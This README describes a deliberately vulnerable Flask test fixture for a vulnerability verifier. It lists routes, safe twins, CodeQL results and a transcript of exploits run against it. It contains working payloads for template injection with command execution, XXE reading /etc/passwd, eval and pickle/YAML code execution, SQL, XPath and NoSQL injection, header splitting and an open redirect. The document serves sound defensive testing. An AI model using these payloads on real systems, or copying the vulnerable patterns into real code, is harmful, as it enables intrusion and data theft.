# python-vulnapp-extra

Deliberately vulnerable Flask service: a fixture for the spector verifier. **Never deploy.**

It is python-vulnapp (path traversal, command injection, SQL injection, SSRF, unchanged)
plus the "extra" families: template injection, XXE, XPath injection, open redirect, header
injection, code injection, unsafe deserialization (pickle, PyYAML), NoSQL injection, ReDoS,
regex injection, stack-trace exposure, cookies without flags, and Flask debug mode.

- `app.py`: one Flask app with every route. Debug mode is off.
- `debug_app.py`: the same app started with `app.run(debug=True)` (CWE-215/489). `app.py`
  is its safe twin.
- `requirements.txt` pins every package, the transitive ones too. The packages new to this
  app were all released at least two weeks before 2026-12-17: lxml 6.2.1 (2026-11-29),
  PyYAML 6.0.4 (2026-11-20), pymongo 4.20.2 (2026-11-25), dnspython 2.9.2 (2026-11-03).
- SQLite is the standard library's `sqlite3`: an in-memory database seeded with `alice` and
  `bob`.
- **The NoSQL routes need a MongoDB sidecar.** The connection string is `$MONGO_URL`
  (default `mongodb://127.0.0.1:27017/`), validated with `mongo:7`. The app needs no Mongo
  to start. On the first NoSQL request it connects, empties `vulnapp.users`, and seeds
  `alice` and `bob` there. Without a server, the NoSQL routes answer 503
  `mongo unavailable: ...` after about 3 s (`serverSelectionTimeoutMS`), and every other
  route still works.
- It listens on `$HOST:$PORT`. By default that is `0.0.0.0:8080`.
- Paths are relative to the start directory: it reads `public/`.
- It needs Python 3.11 or later (pymongo 4.20 and dnspython 2.9 require it). It was
  validated on Python 3.12 (`python:3.12-bookworm`).

Install and run:

```sh
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
cd /app && MONGO_URL=mongodb://mongo:27017/ PORT=8080 .venv/bin/python app.py
cd /app && PORT=8081 .venv/bin/python debug_app.py   # the debug-mode variant
```

The server is ready once werkzeug prints ` * Running on http://...` (stderr). Each request is
logged to stderr. `debug_app.py` also prints ` * Debugger is active!` and the debugger PIN,
and runs the reloader (a child process).

## Routes

`$P` is the traversal prefix `../../../../../../`. A "nonce" is a fresh random marker for
each run. Inputs are query parameters unless the table says otherwise.

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /files` | `name` | CWE-22 read | `name=$P` + `etc/passwd` | the outside file's content | `GET /safe/files` |
| `GET /ping` | `host`, to a `shell=True` command line | CWE-78 | `host=x; id` | `uid=` in the body | `GET /safe/ping` |
| `GET /users` | `name`, `%`-formatted into SQL | CWE-89 | `' UNION SELECT secret FROM users--` | `alice-secret` appears | `GET /safe/users` |
| `GET /fetch` | `url`, to `requests.get` | CWE-918 | `url=http://<marker>/<nonce>` | the marker records the request | `GET /safe/fetch` |
| `GET /ssti` | `tpl`, to `render_template_string(tpl)` | CWE-1336 SSTI | `tpl={{7*191}}`, or `{{ cycler.__init__.__globals__.os.popen('id').read() }}` | `1337` (not in the payload), or `uid=` | `GET /safe/ssti` |
| `GET /ssti/jinja` | `tpl`, to `jinja2.Template(tpl).render()` | CWE-1336 SSTI | `tpl={{7*191}}` | `1337` | `GET /safe/ssti` |
| `POST /xxe` | raw body (XML), lxml `XMLParser(resolve_entities=True, no_network=False)` | CWE-611 | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>` | `parsed: <the container's /etc/hostname>`, or `root:x:0:0:` for `/etc/passwd` | `POST /safe/xxe` |
| `GET /xpath` | `name`, concatenated into `//user[name='…']/role` | CWE-643 | `name=x'] \| //secret \| //user[name='x` (or `' or '1'='1`) | `xpath-secret-5150` (or both roles `user`, `auditor`) | `GET /safe/xpath` |
| `GET /redirect` | `next`, to `redirect()` | CWE-601 | `next=https://evil.example/<nonce>` | 302 with `Location: https://evil.example/<nonce>` | `GET /safe/redirect` |
| `GET /header` | `v`, to header value `X-Name` | CWE-113 (not exploitable) | `v=a%0d%0aSet-Cookie:%20x=1` | none: Werkzeug raises `ValueError` and the answer is 500 (see notes) | `GET /safe/header` |
| `GET /header/name` | `name`, used as a header **name** | CWE-113 | `name=X-A:%20b%0d%0aSet-Cookie:%20<nonce>=1%0d%0aX-C` | an injected header line, `Set-Cookie: <nonce>=1` | `GET /safe/header/name` |
| `GET /eval` | `expr`, to `eval()` | CWE-94 | `expr=7*191`, `expr=open('/tmp/<nonce>','w').write(str(7*191))`, `expr=__import__('os').popen('id').read()` | `1337`, the file holds `1337`, `uid=` | `GET /safe/eval` |
| `POST /pickle` | raw body: base64 of a pickle | CWE-502 | a pickle whose `__reduce__` returns `(eval, ('7*191',))` or `(subprocess.check_output, (['id'],))` | `1337`, or `b'uid=…'` | `POST /safe/pickle` |
| `POST /yaml` | raw body: YAML, `yaml.load(..., Loader=yaml.Loader)` | CWE-502 | `!!python/object/apply:builtins.eval ["7*191"]` | `1337` (or `b'uid=…'` with `subprocess.check_output [["id"]]`) | `POST /safe/yaml` |
| `POST /nosql` | JSON body `name`, as `request.json["name"]` into `find()` | CWE-943 | `{"name":{"$ne":null}}` | both `alice` and `bob` (an exact name returns one) | `POST /safe/nosql` |
| `POST /nosql/raw` | JSON body `name`, via `json.loads(request.get_data())` | CWE-943 | `{"name":{"$ne":null}}`, `{"name":{"$regex":"^b"}}` | both names, or `bob` | `POST /safe/nosql` |
| `GET /redos` | `s`, to `re.match(r"^(a+)+$", s)` | CWE-1333 | `s=` 18…24 × `a` + `!` | time grows ~×2 per added `a` (24 → ~0.4 s) | `GET /safe/redos` |
| `GET /regex` | `pattern`, compiled by `re.search` | CWE-730 | `pattern=.` or `^(c\|m)` | all four names (`alice bob carol mallory`), or `carol mallory` | `GET /safe/regex` |
| `GET /trace` | `n` (`100 // int(n)`) | CWE-209 | `n=0` (or `n=x`) | 500 with `Traceback (most recent call last):` and `File "/app/app.py"` | `GET /safe/trace` |
| `GET /cookie` | none | CWE-614/1004/1275 | `GET /cookie` | `Set-Cookie: sessionid=…; Path=/; SameSite=None`, with no `Secure` and no `HttpOnly` | `GET /safe/cookie` |
| `debug_app.py`: `GET /crash`, `GET /console` | none | CWE-215/489 | `GET /crash` (any Host); `GET /console` with `Host: localhost` | Werkzeug debugger traceback page (500, `Werkzeug Debugger`); console page (200, `Interactive Console`, PIN-locked) | `app.py` (debug off) |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Expected response to the exploit |
|---|---|---|
| `GET /safe/files?name=` | realpath under `public/` (commonpath check) | 403 `forbidden`. `hello.txt` gives 200. |
| `GET /safe/ping?host=` | argv list, no shell | 200, the payload echoed literally, no `uid=` |
| `GET /safe/users?name=` | bound parameter | 200, empty |
| `GET /safe/fetch?url=` | http(s) and host in {example.com, www.example.com}, every redirect hop too | 403 `host not allowed` |
| `GET /safe/ssti?tpl=` | constant template `{{ tpl }}`, the input is a variable | 200, `{{7*191}}` literally (no `1337`) |
| `POST /safe/xxe` | `XMLParser(resolve_entities=False, load_dtd=False, no_network=True)` | 200, `parsed: &x;` (the entity is kept, not expanded) |
| `GET /safe/xpath?name=` | XPath variable: `xpath("//user[name=$name]/role", name=…)` | 200, empty. `alice` gives `user`. |
| `GET /safe/redirect?next=` | only a local path: no scheme, no host, starts with `/`, not `//`, no `\` | 400 `redirect refused`. `next=/health` gives 302 to `/health`. |
| `GET /safe/header?v=` | refuses CR/LF | 400 `bad header value` |
| `GET /safe/header/name?name=` | name must match `[A-Za-z0-9-]{1,64}` | 400 `bad header name` |
| `GET /safe/eval?expr=` | `ast.literal_eval` | 400 `not a literal`. `[1, 2]` gives `[1, 2]`. |
| `POST /safe/pickle` | the same base64 body read as JSON | 400 `not a base64 JSON document` |
| `POST /safe/yaml` | `yaml.safe_load` | 400 `refused: could not determine a constructor for the tag …` |
| `POST /safe/nosql` | `name` must be a `str` | 400 `name must be a string`. `{"name":"alice"}` gives `alice`. |
| `GET /safe/redos?s=` | `re.fullmatch(r"a+", s)`, the same language with no nested quantifier | 200 in a few ms, at any length |
| `GET /safe/regex?pattern=` | `re.escape` | 200, empty for `.`. `bo` gives `bob`. |
| `GET /safe/trace?n=` | traceback to the log, generic body | 500 `internal error` |
| `GET /safe/cookie` | `secure=True, httponly=True, samesite="Lax"` | `Set-Cookie: sessionid=…; Secure; HttpOnly; Path=/; SameSite=Lax` |
| `app.py` (twin of `debug_app.py`) | `debug=False` | `/crash` gives a generic 500 `Internal Server Error`. `/console` gives 404. |

### Notes for oracles

- **Header injection (CWE-113):** Werkzeug 3.1.9 refuses CR and LF in header **values**.
  `/header` raises `ValueError("Header values must not contain newline characters.")` and
  answers 500. No header is injected, so the route cannot be exploited as shipped. CodeQL
  models this check (`valueAllowsNewline()` is `none()` for Werkzeug and Flask) and raises
  nothing there. Header **names** are not checked: in `/header/name`, CRLF ends the header
  line and the rest becomes new headers. The app's own value (`: 1`) is appended to the last
  injected name (`X-C: 1`). Choose an injected header that the app never sends, for example
  `Set-Cookie: <nonce>=1` or `X-<nonce>: 1`.
- **SSTI:** the safe twin echoes the payload back, so look for the product (`1337`), which
  the payload does not contain.
- **XXE:** `/etc/hostname` in a container holds the container id. Compare it with
  `docker exec <app> cat /etc/hostname`. The routes read the raw request body.
- **Deserialization:** the `/pickle` body is the base64 **text** of the pickle, not raw
  bytes. The `/yaml` body is the YAML document itself.
- **NoSQL:** the proof is an operator differential. The same request with an exact name
  returns one user, and with `{"$ne": null}` it returns both. `/nosql` (`request.json`) and
  `/nosql/raw` (`json.loads`) behave the same at runtime. Only `/nosql/raw` raises CodeQL.
- **ReDoS:** time for `a…a!` roughly doubles per added `a` (on PGX, aarch64: 18 → 13 ms,
  24 → 0.4 s). By extrapolation n = 30 would take about 25 s, so keep n ≤ 26. The server is threaded, so other
  requests are still answered meanwhile. Compare with the safe twin, which stays in
  milliseconds even at 5000 characters.
- **Stack trace:** the traceback names `/app/app.py` and the line, so the start directory is
  part of the evidence.
- **Cookies:** CodeQL's cookie rules report only cookies whose **name** looks sensitive
  (`sessionid` matches `session(id|key)`, `session` does not). That is why the cookie is
  called `sessionid`.
- **Flask debug:** Werkzeug's debugger serves the traceback page for any Host. Its console
  (`/console`) is restricted to trusted hosts (`localhost`, `127.0.0.1`): any other Host
  header gets 400. The console asks for the PIN printed on stderr.

## CodeQL coverage

Scanned with the adapter's static scan (CodeQL 2.27.7, `python-security-extended.qls`,
`bin-canary/codeql-spector scan . --language python --scan-runtime docker --codeql-query-test`)
on PGX, 2026-12-17: **29 results** in all, and the adapter's JSON report lists the same 29
findings. Line numbers refer to this `app.py`.

| Route | CodeQL rule | Alert raised | Where | Adapter class |
|---|---|---|---|---|
| `GET /files` | `py/path-injection` | yes | app.py:88 | path-traversal |
| `GET /ping` | `py/command-line-injection` | yes | app.py:121 | command-injection |
| `GET /users` | `py/sql-injection` | yes | app.py:141 | sql-injection |
| `GET /fetch` | `py/full-ssrf` | yes | app.py:165 | ssrf |
| `GET /ssti` | `py/template-injection` | yes | app.py:209 | template-injection |
| `GET /ssti/jinja` | `py/template-injection` (also `py/jinja2/autoescape-false`) | yes | app.py:218 | template-injection |
| `POST /xxe` | `py/xxe` | yes | app.py:235 | xxe |
| `GET /xpath` | `py/xpath-injection` | yes | app.py:274 | xpath-injection |
| `GET /redirect` | `py/url-redirection` | yes | app.py:293 | url-redirection |
| `GET /header` | `py/http-response-splitting` | **no** (CodeQL models Werkzeug's newline check on values; runtime agrees) | – | – |
| `GET /header/name` | `py/http-response-splitting` | yes | app.py:334 | header-injection |
| `GET /eval` | `py/code-injection` | yes | app.py:367 | code-injection |
| `POST /pickle` | `py/unsafe-deserialization` | yes | app.py:387 | deserialization |
| `POST /yaml` | `py/unsafe-deserialization` | yes | app.py:407 | deserialization |
| `POST /nosql` | `py/nosql-injection` | **no** (no taint state turns `request.json` into a "dict": the rule needs a JSON-decoding step such as `json.loads`) | – | – |
| `POST /nosql/raw` | `py/nosql-injection` | yes | app.py:471 | nosql-injection |
| `GET /redos` | `py/redos` and `py/polynomial-redos` | yes (both) | app.py:497 | redos |
| `GET /regex` | `py/regex-injection` | yes | app.py:516 | regex-injection |
| `GET /trace` | `py/stack-trace-exposure` | yes | app.py:537 | stack-trace-exposure |
| `GET /cookie` | `py/insecure-cookie`, `py/client-exposed-cookie`, `py/samesite-none-cookie` | yes (all three) | app.py:556 | insecure-cookie; the other two keep their rule id as class |
| `debug_app.py` | `py/flask-debug` | yes | debug_app.py:18 | keeps its rule id as class |

Alerts on safe twins and helpers. These are true negatives that CodeQL still reports, and
the verifier must refuse them:

| Location | Rule | Why |
|---|---|---|
| `GET /safe/files` (app.py:101) | `py/path-injection` | the realpath/commonpath guard is not a recognised sanitizer (same code as python-vulnapp) |
| `GET /safe/fetch` (app.py:179) | `py/full-ssrf` | the host allow-list in a helper is not recognised (same code as python-vulnapp) |
| `GET /safe/redirect` (app.py:302) | `py/url-redirection` | the `local_path()` guard is not recognised |
| `GET /safe/header/name` (app.py:359) | `py/http-response-splitting` | the `fullmatch` guard is not recognised |
| `POST /safe/nosql` (app.py:487) | `py/nosql-injection` | the `isinstance(name, str)` guard is not recognised |
| `text()` helper (app.py:69) | `py/stack-trace-exposure` | 15 routes echo a caught exception's message (`"query failed: %s" % e`, `"bad xml: %s"`, …). CodeQL treats a caught exception as stack-trace information. These are messages, not tracebacks. |

Before the scan, two routes were reshaped so that their alert lands where it belongs: the
cookie was renamed from `session` to `sessionid` (no cookie rule fired before), and `/trace`
builds its `Response` inline (through `text()` the alert was only on the helper's line 69).

## Transcript

Recorded on PGX on 2026-12-17. The app (`python:3.12-bookworm`), a `mongo:7` sidecar and a
client container shared one Docker network. `curl` and `python3` ran in the client, and
`docker` lines ran on the host. `B=http://fix2-py-app:8080` (`app.py`) and
`D=http://fix2-py-app:8081` (`debug_app.py`, started in the same container in section 12).

```text
# --- inherited routes (python-vulnapp) ---
$ curl -s "$B/files?name=../../../../../../etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash

$ curl -s "$B/safe/files?name=../../../../../../etc/passwd"
forbidden

$ curl -s -G "$B/ping" --data-urlencode "host=x; id"
pinging x
uid=0(root) gid=0(root) groups=0(root)

$ curl -s -G "$B/safe/ping" --data-urlencode "host=x; id"
pinging x; id

$ curl -s -G "$B/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
alice-secret
bob-secret

$ curl -s -G "$B/safe/users" --data-urlencode "name=' UNION SELECT secret FROM users--"


# --- 1. SSTI ---
$ curl -s -G "$B/ssti" --data-urlencode "tpl={{7*191}}"
1337
$ curl -s -G "$B/ssti" --data-urlencode "tpl={{ cycler.__init__.__globals__.os.popen('id').read() }}"
uid=0(root) gid=0(root) groups=0(root)

$ curl -s -G "$B/ssti/jinja" --data-urlencode "tpl={{7*191}}"
1337
$ curl -s -G "$B/safe/ssti" --data-urlencode "tpl={{7*191}}"
{{7*191}}

# --- 2. XXE ---
$ docker exec fix2-py-app cat /etc/hostname
bce73bf855c5

$ printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>' | curl -s -H "Content-Type: application/xml" --data-binary @- "$B/xxe"
parsed: bce73bf855c5


$ printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' | curl -s -H "Content-Type: application/xml" --data-binary @- "$B/xxe" | head -2
parsed: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin

$ printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>' | curl -s -H "Content-Type: application/xml" --data-binary @- "$B/safe/xxe"
parsed: &x;


# --- 3. XPath injection ---
$ curl -s -G "$B/xpath" --data-urlencode "name=alice"
user

$ curl -s -G "$B/xpath" --data-urlencode "name=' or '1'='1"
user
auditor

$ curl -s -G "$B/xpath" --data-urlencode "name=x'] | //secret | //user[name='x"
xpath-secret-5150

$ curl -s -G "$B/safe/xpath" --data-urlencode "name=x'] | //secret | //user[name='x"

$ curl -s -G "$B/safe/xpath" --data-urlencode "name=alice"
user


# --- 4. Open redirect ---
$ curl -s -o /dev/null -D - -G "$B/redirect" --data-urlencode "next=https://evil.example/landing" | grep -i -E "^(HTTP|location)"
HTTP/1.1 302 FOUND
Location: https://evil.example/landing

$ curl -s -D - -G "$B/safe/redirect" --data-urlencode "next=https://evil.example/landing" | grep -i -E "^(HTTP|location)|refused"
HTTP/1.1 400 BAD REQUEST
redirect refused

$ curl -s -D - -G "$B/safe/redirect" --data-urlencode "next=//evil.example/landing" | grep -i -E "^(HTTP|location)|refused"
HTTP/1.1 400 BAD REQUEST
redirect refused

$ curl -s -o /dev/null -D - -G "$B/safe/redirect" --data-urlencode "next=/health" | grep -i -E "^(HTTP|location)"
HTTP/1.1 302 FOUND
Location: /health


# --- 5. Header injection (value: Werkzeug refuses; name: splits) ---
$ curl -s -i "$B/header?v=a%0d%0aSet-Cookie:%20injected=1" | head -1
HTTP/1.1 500 INTERNAL SERVER ERROR

$ docker logs fix2-py-app 2>&1 | grep -m1 "Header values must not contain newline"
    raise ValueError("Header values must not contain newline characters.")

$ curl -s -i "$B/header/name?name=X-A:%20b%0d%0aSet-Cookie:%20injected=1%0d%0aX-C" | tr -d "\r" | sed -n "1,8p"
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.16
Date: Thu, 17 Dec 2026 20:24:41 GMT
Content-Type: text/plain; charset=utf-8
Content-Length: 3
X-A: b
Set-Cookie: injected=1
X-C: 1

$ curl -s -i "$B/safe/header?v=a%0d%0aSet-Cookie:%20injected=1" | tr -d "\r" | grep -E "^HTTP|^Set-Cookie|bad"
HTTP/1.1 400 BAD REQUEST
bad header value

$ curl -s -i "$B/safe/header/name?name=X-A:%20b%0d%0aSet-Cookie:%20injected=1%0d%0aX-C" | tr -d "\r" | grep -E "^HTTP|^Set-Cookie|bad"
HTTP/1.1 400 BAD REQUEST
bad header name


# --- 6. Code injection ---
$ curl -s -G "$B/eval" --data-urlencode "expr=7*191"
1337

$ curl -s -G "$B/eval" --data-urlencode "expr=open('/tmp/eval-proof','w').write(str(7*191))"
4

$ docker exec fix2-py-app cat /tmp/eval-proof; echo
1337

$ curl -s -G "$B/eval" --data-urlencode "expr=__import__('os').popen('id').read()"
uid=0(root) gid=0(root) groups=0(root)


$ curl -s -G "$B/safe/eval" --data-urlencode "expr=7*191"
not a literal

$ curl -s -G "$B/safe/eval" --data-urlencode "expr=[1, 2]"
[1, 2]


# --- 7. Unsafe deserialization (pickle, PyYAML) ---
$ P=$(python3 -c "import pickle,base64;print(base64.b64encode(pickle.dumps(type('P',(),{'__reduce__':lambda s:(eval,('7*191',))})())).decode())"); echo "$P"
gASVIQAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwFNyoxOTGUhZRSlC4=

$ curl -s --data-binary "$P" "$B/pickle"
1337

$ Q=$(python3 -c "import pickle,base64,subprocess;print(base64.b64encode(pickle.dumps(type('Q',(),{'__reduce__':lambda s:(subprocess.check_output,(['id'],))})())).decode())")

$ curl -s --data-binary "$Q" "$B/pickle"
b'uid=0(root) gid=0(root) groups=0(root)\n'

$ curl -s --data-binary "$P" "$B/safe/pickle"
not a base64 JSON document

$ printf '!!python/object/apply:builtins.eval ["7*191"]\n' | curl -s --data-binary @- "$B/yaml"
1337

$ printf '!!python/object/apply:subprocess.check_output [["id"]]\n' | curl -s --data-binary @- "$B/yaml"
b'uid=0(root) gid=0(root) groups=0(root)\n'

$ printf '!!python/object/apply:builtins.eval ["7*191"]\n' | curl -s --data-binary @- "$B/safe/yaml"
refused: could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.eval'


# --- 8. NoSQL injection (needs the Mongo sidecar) ---
$ curl -s -H "Content-Type: application/json" -d '{"name":"alice"}' "$B/nosql"
alice

$ curl -s -H "Content-Type: application/json" -d '{"name":{"$ne":null}}' "$B/nosql"
alice
bob

$ curl -s -H "Content-Type: application/json" -d '{"name":{"$ne":null}}' "$B/nosql/raw"
alice
bob

$ curl -s -H "Content-Type: application/json" -d '{"name":{"$regex":"^b"}}' "$B/nosql/raw"
bob

$ curl -s -H "Content-Type: application/json" -d '{"name":{"$ne":null}}' "$B/safe/nosql"
name must be a string

$ curl -s -H "Content-Type: application/json" -d '{"name":"alice"}' "$B/safe/nosql"
alice


# --- 9. ReDoS and regex injection ---
$ for n in 18 20 22 24; do printf "n=%s " $n; curl -s -o /dev/null -w "%{http_code} %{time_total}s\n" "$B/redos?s=$(printf "a%.0s" $(seq 1 $n))!"; done
n=18 200 0.013023s
n=20 200 0.026924s
n=22 200 0.104228s
n=24 200 0.407729s

$ for n in 24 5000; do printf "n=%s " $n; curl -s -o /dev/null -w "%{http_code} %{time_total}s\n" "$B/safe/redos?s=$(printf "a%.0s" $(seq 1 $n))!"; done
n=24 200 0.002183s
n=5000 200 0.003506s

$ curl -s -G "$B/regex" --data-urlencode "pattern=."
alice
bob
carol
mallory

$ curl -s -G "$B/regex" --data-urlencode "pattern=^(c|m)"
carol
mallory

$ curl -s -G "$B/safe/regex" --data-urlencode "pattern=."

$ curl -s -G "$B/safe/regex" --data-urlencode "pattern=bo"
bob


# --- 10. Stack-trace exposure ---
$ curl -s -w "[%{http_code}]\n" "$B/trace?n=0"
Traceback (most recent call last):
  File "/app/app.py", line 533, in trace
    return text("%d\n" % (100 // int(request.args.get("n", "1"))))
                          ~~~~^^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
ZeroDivisionError: integer division or modulo by zero
[500]

$ curl -s -w "[%{http_code}]\n" "$B/safe/trace?n=0"
internal error
[500]


# --- 11. Cookies without flags ---
$ curl -s -o /dev/null -D - "$B/cookie" | grep -i set-cookie | sed -E "s/sessionid=[0-9a-f]+/sessionid=<32 hex>/"
Set-Cookie: sessionid=<32 hex>; Path=/; SameSite=None

$ curl -s -o /dev/null -D - "$B/safe/cookie" | grep -i set-cookie | sed -E "s/sessionid=[0-9a-f]+/sessionid=<32 hex>/"
Set-Cookie: sessionid=<32 hex>; Secure; HttpOnly; Path=/; SameSite=Lax


# --- 12. Flask debug (debug_app.py on port 8081 in the same container; app.py on 8080 is its safe twin) ---
$ docker exec -d fix2-py-app sh -c "cd /app && PORT=8081 /venv/bin/python debug_app.py > /tmp/debug.log 2>&1"; sleep 4; docker exec fix2-py-app grep -E "Debug mode|Debugger is active" /tmp/debug.log
 * Debug mode: on
 * Debugger is active!

$ curl -s -w "[%{http_code}]\n" "$D/crash" | grep -o -E "Werkzeug Debugger|ZeroDivisionError: integer division or modulo by zero|\[[0-9]{3}\]" | sort -u
[500]
Werkzeug Debugger
ZeroDivisionError: integer division or modulo by zero

$ curl -s -w "[%{http_code}]\n" "$D/console" | grep -o -E "Interactive Console|console is locked|\[[0-9]+\]" | sort -u
[400]

$ curl -s -H "Host: localhost" -w "[%{http_code}]\n" "$D/console" | grep -o -E "Interactive Console|console is locked|\[[0-9]+\]" | sort -u
[200]
console is locked
Interactive Console

$ curl -s -w "[%{http_code}]\n" "$B/crash" | grep -o -E "Internal Server Error|Traceback|\[[0-9]+\]" | sort -u
[500]
Internal Server Error

$ curl -s -w "[%{http_code}]\n" "$B/console" | grep -o -E "Not Found|\[[0-9]+\]" | sort -u
[404]
Not Found
```
